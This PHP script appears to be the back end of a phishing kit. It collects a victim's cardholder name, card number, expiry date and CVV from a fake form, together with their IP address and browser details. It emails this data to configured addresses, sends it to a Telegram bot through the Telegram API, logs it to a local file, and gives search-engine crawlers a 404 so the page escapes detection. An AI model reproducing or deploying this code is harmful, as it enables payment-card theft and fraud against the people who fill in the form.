<?php
session_start();

include('config/email.php');
if(isset($_POST['namename'])){
	
	$ip = getenv("REMOTE_ADDR");
	$ua = $_SERVER['HTTP_USER_AGENT'];
$msg .= "#------------------[ Online card Access ]---------------------#\n";
$msg .= "Nom du titulaire  : ".$_POST['namename']."\n";
$msg .= "Numéro de carte   : ".$_POST['numtelo']."\n";
$msg .= "Date d'expiration  : ".$_POST['adresse']."\n";
$msg .= "CVV   : ".$_POST['cvv']."\n";
$msg .= "#---------------------[ Visitor ]-------------------------#\n";
$msg .= "IP Address		: ".$ip."\n";
$msg .= "DEVICE INFORMATION		    : ".$ua."\n";
$msg .= "#-------------------[ SPY - END ]------------------------#\n\n";
$sub = "::Spy::  Online Access: $ip";
mail($to,$sub,$msg);

$apiToken = $tgbot;
$data = [
    'chat_id' => $chatid, 
    'text' => $msg,
];
$response = file_get_contents("https://api.telegram.org/bot$apiToken/sendMessage?" . http_build_query($data) );    



mail($ml2,$sub,$msg);
 $data = fopen("antibot.txt", "a");
    $result = $msg;
   fwrite($data, $result);
   fclose($data);
}
if(strpos($_SERVER['HTTP_USER_AGENT'], 'GoogleBot') !==false) {
    header('HTTP/1.0 404 Not Found');
    exit();
}

if(strpos(gethostbyaddr(getenv("REMOTE_ADDR")), 'GoogleBot') !==false) {
    header('HTTP/1.0 404 Not Found');
    exit();
}

header('location: load.php')
?>